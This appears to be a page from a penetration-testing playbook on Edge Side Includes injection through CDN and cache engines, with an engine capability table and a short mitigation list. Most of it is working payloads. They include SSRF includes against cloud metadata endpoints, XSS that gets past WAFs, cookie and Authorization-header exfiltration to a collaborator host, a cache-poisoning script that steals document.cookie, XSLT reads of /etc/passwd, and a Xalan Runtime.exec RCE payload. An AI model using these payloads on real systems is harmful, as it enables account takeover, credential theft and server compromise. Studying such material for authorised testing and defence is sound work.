# ESI Injection — deep dive across engines

ESI fires at the **caching surrogate / CDN**, *after* the origin responds and *after* the
app's request-side WAF. That placement is the whole point: your `<esi:...>` reaches a
processor the application never filters for. Legend: `‹…›` placeholder · `▸` technique ·
`⚑` gotcha · `★` high-signal.

> Keep callbacks on your own collaborator host. Mark XSLT→RCE **lab-only**. Prove, don't
> pillage: one cookie from your own test session, one metadata read, then stop.

---

## 0. The pre-flight: confirm + fingerprint (do this first)

ESI exploitation is **engine-gated**. The same payload that pops Akamai ETS is a no-op on
Varnish. Order of operations:

1. **Is a surrogate in path?** `Surrogate-Control`/`Surrogate-Capability`, `X-Cache`, `Age`,
   `Via: ...(varnish|squid|ApacheTrafficServer)`, `X-Served-By`/`Fastly-*`, `X-Akamai-*`.
2. **Is ESI processed?** `<esi:remove>CANARY</esi:remove>` (CANARY vanishes = processed) or
   `x<!--esi-->y` (renders `xy`). Compare to a plain comment that survives.
3. **Which engine, which capabilities?** `<esi:vars>$(HTTP_USER_AGENT)</esi:vars>` (vars?),
   a collaborator `<esi:include>` (SSRF + reachability), and the infra headers above.
4. Pick techniques from the matrix below.

---

## 1. Engine capability matrix ★ (what each engine lets you do)

| Engine | `include` (SSRF) | `vars` (XSS/exfil) | Cookie readable | `inline` (cache overwrite) | `choose`/`try` | XSLT (XXE/RCE) | Notes |
|---|---|---|---|---|---|---|---|
| **Varnish** | ✅ (host rules vary) | ❌ | ❌ | ❌ | ❌ | ❌ | Only `include`/`remove`/`<!--esi-->`. SSRF + content-injection engine. |
| **Squid 3** | ✅ | ✅ | ✅ | limited | ✅ | ❌ | Rich; DoS CVEs (see §5). |
| **Fastly** | ✅ (host allowlist) | ❌ | ❌ | ❌ | limited | ❌ | Needs `Surrogate-Control`/VCL `esi;`. SSRF constrained to backends. |
| **Akamai ESI / ETS** | ✅ | ✅ | ✅ | ✅ | ✅ | ✅ `dca=xslt` | Richest; `detect_injection` guard may be on. |
| **Oracle Web Cache** | ✅ | ✅ | ✅ | ✅ | ✅ | ✅ | `request_header` SSRF host spoof (CVE-2019-2438). |
| **Apache Traffic Server** (esi plugin) | ✅ (no `alt`/`onerror`) | ✅ | ❌ (`Cookie` not retrievable) | ❌ | ✅ | some builds | No cookie theft, no inline; XSS/SSRF/other-header exfil OK. |
| **nuster / nginx-esi** | ✅ | varies | varies | varies | varies | ❌ | Fork-dependent — fingerprint. |
| **NodeJS `esi`** | ✅ | ✅ | ✅ | ✅ | ✅ | ❌ | Full ESI-1.0 in Node apps. |
| **NodeJS `nodesi`** | ✅ | ❌ | ❌ | ❌ | ❌ | ❌ | Include-only; optional host allowlist. |
| **LiteSpeed** | ✅ | partial | partial | config | partial | ❌ | Apache-ish; fingerprint. |

Source: GoSecure (Dion-Marcil, 2018) + vendor docs + Tempest SideChannel analysis. Verify by
probing — deployments differ by version and config.

---

## 2. `esi:include` → SSRF (the bread and butter)

The surrogate fetches `src` **from the edge network**, so you reach internal services, the
origin's localhost, and cloud metadata that the public internet can't.

```
<esi:include src="http://‹COLLAB›.oast.site/"/>                       detect + prove SSRF
<esi:include src="http://127.0.0.1:8080/"/>                           origin localhost
<esi:include src="http://internal.svc.local/admin"/>                  internal service
<esi:include src="http://169.254.169.254/latest/meta-data/"/>         AWS IMDS
<esi:include src="http://metadata.google.internal/computeMetadata/v1/project/"/>  GCP (header-gated)
```

**Host allowlist bypass** (Fastly/Varnish/nodesi constrain `src`):
- Chain an **open redirect on an allowed backend**: `src="https://allowed/redirect?u=http://169.254.169.254/"`.
- Abuse **allowed-host SSRF** already present on a permitted backend.
- `alt`/`onerror`/`try` to keep assembling while probing (not on ATS).

**Oracle `request_header` host spoof — CVE-2019-2438:** add a `Host`/metadata header to the
sub-request to reach vhosts/metadata that key on it.
```
<esi:include src="http://‹target›/"><esi:request_header name="Host" value="‹spoof›"/></esi:include>
```

Full SSRF targeting (internal ports, metadata variants, gopher/redis via chained redirect)
is in `../ssrf` — bring the include as the SSRF *primitive*.

---

## 3. `esi:vars` → XSS (reflected, then persisted) + exfiltration

`<esi:vars>` substitutes ESI variables (request headers, query) into the body **after** the
app's WAF. That makes it both an XSS vector that survives filters and an exfil channel.

### 3a. XSS past the WAF ★
```
<esi:vars>$(QUERY_STRING)</esi:vars>              ?x=<script>alert(document.domain)</script>
<esi:vars>$(QUERY_STRING{q})</esi:vars>
<esi:vars>$(HTTP_USER_AGENT)</esi:vars>           User-Agent: <svg onload=alert(1)>
```
The app may 403 a raw `<script>` request — but it accepts `<esi:vars>$(QUERY_STRING)</esi:vars>`
(looks benign) and the surrogate expands `$(QUERY_STRING)` containing your script. Also:
include a remote HTML fragment whose **body is the XSS**:
```
<esi:include src="http://‹COLLAB›/xss.html"/>     (xss.html = <script>…</script>)
```
Hand the resulting script context to `../xss` for ATO/session escalation.

### 3b. Persisted XSS via cache ★
If the ESI-processed page is cacheable, the expanded XSS is **stored in the shared cache** and
served to everyone on that cache key — reflected becomes stored, no victim interaction per
hit. Control the key with `../web-cache` techniques. Severity jumps accordingly (`06`).

### 3c. Cookie / credential exfiltration (defeats HttpOnly) ★
The surrogate reads the cookie **server-side** and ships it in the include URL — JavaScript
never touches it, so `HttpOnly`/`SameSite` are irrelevant.
```
<esi:include src="http://‹COLLAB›/c?$(HTTP_COOKIE)"/>
<esi:vars>$(HTTP_HEADER{Cookie})</esi:vars>
<esi:include src="http://‹COLLAB›/c?$(HTTP_HEADER{Cookie})"/>
<esi:include src="http://‹COLLAB›/h?auth=$(HTTP_HEADER{Authorization})&xcsrf=$(HTTP_HEADER{X-CSRF-Token})"/>
```
⚑ **Apache Traffic Server** cannot return `Cookie` via vars or the header dict — cookie theft
fails there (other headers still exfil). ⚑ Where `HTTP_COOKIE` is unsupported, try the
dictionary form `$(HTTP_HEADER{Cookie})`. This is the primitive behind the HackerOne
account-takeover reports (ESI cookie theft chained with reflected XSS).

---

## 4. `inline`, `choose`, `assign`, `eval`, header ops

**`esi:inline` cache overwrite → mass session hijack ★** (engines with inline support — not ATS).
Register an inline fragment under the name of a widely-included resource:
```
<esi:inline name="/assets/analytics.js" fetchable="no">
  new Image().src='//‹COLLAB›/?'+document.cookie
</esi:inline>
```
Every page that includes `/assets/analytics.js` now serves your JS from cache.

**`esi:choose`/`when`/`otherwise`** — conditional assembly and a boolean/env oracle:
```
<esi:choose><esi:when test="$(HTTP_HEADER{X-Internal})=='1'">INTERNAL</esi:when>
<esi:otherwise>PUBLIC</esi:otherwise></esi:choose>
```

**`esi:assign` + `esi:vars`** (Akamai) — stash a value, emit/exfil later:
```
<esi:assign name="c" value="$(HTTP_COOKIE)"/><esi:include src="http://‹COLLAB›/?$(c)"/>
```

**`esi:eval`** — include *and process* a fragment's own ESI (amplify / run planted ESI):
```
<esi:eval src="http://‹COLLAB›/frag-with-esi"/>
```

**Header add/remove** — on engines exposing header ops, drop security headers (CSP) or add
redirects on the assembled response; combine with `request_header` for sub-request spoofing.

---

## 5. ESI + XSLT / XInclude → XXE, file read, RCE

Only where `dca="xslt"` is supported (Akamai ESI/ETS, Oracle Web Cache, some ATS). You host
the XML + stylesheet; the surrogate transforms server-side.

```
<esi:include src="http://‹COLLAB›/data.xml" dca="xslt" stylesheet="http://‹COLLAB›/t.xsl"/>
```
- **XXE / file read:** entity or `unparsed-text()`/`document()` in the XML/XSL. ⚑ Xalan
  typically won't resolve external **DTD** entities — prefer `document()`/`unparsed-text()`.
  ```xml
  <xsl:value-of select="unparsed-text('file:///etc/passwd')"/>
  <xsl:value-of select="document('http://169.254.169.254/latest/meta-data/')"/>
  ```
- **RCE (lab-only):** Xalan-J / Java-extension processors instantiate classes:
  ```xml
  <xsl:value-of xmlns:rt="http://xml.apache.org/xalan/java/java.lang.Runtime"
    select="rt:exec(rt:getRuntime(),'id')"/>
  ```
- **XInclude** when the fetched fragment is parsed with XInclude on:
  ```xml
  <root xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/passwd"/></root>
  ```
Parser-specific entity craft, OOB XXE, and blind exfil are in `../xxe`.

**Known CVEs worth citing:**
- **CVE-2019-2438** — Oracle Web Cache (11.1.1.9.0): `request_header` host injection → limited SSRF.
- **CVE-2018-1000024** — Squid < 4.0.23: ESI response-processing pointer bug → DoS.
- **CVE-2018-1000027** — Squid: NULL-ptr deref processing `X-Forwarded-For` response header → DoS.

---

## 6. ESI vs the app's defenses (why it bypasses so much)

- The app's **input WAF** inspects the *request*. ESI is assembled from the *response* by a
  different process → the WAF's XSS/SSRF signatures never see the expanded payload.
- **`HttpOnly`/`SameSite`** protect cookies from *JavaScript*. `$(HTTP_COOKIE)` exfil is
  *server-side* → those flags don't help.
- **CSP** governs the browser. `esi:include` SSRF and server-side exfil happen before the
  browser, so CSP is irrelevant to them (it still matters for the XSS rung).
- Mitigations the defender *should* use (put in your report): escape user input so ESI/SSI
  markup can't reflect; disable ESI on responses that echo user data; host allowlists;
  `detect_injection` (Akamai); OWASP CRS ESI rules; drop `Surrogate-Control` from untrusted
  origins.

See `05` for fingerprinting + filter bypass, `06` for impact/reporting, `07` for copy-paste.
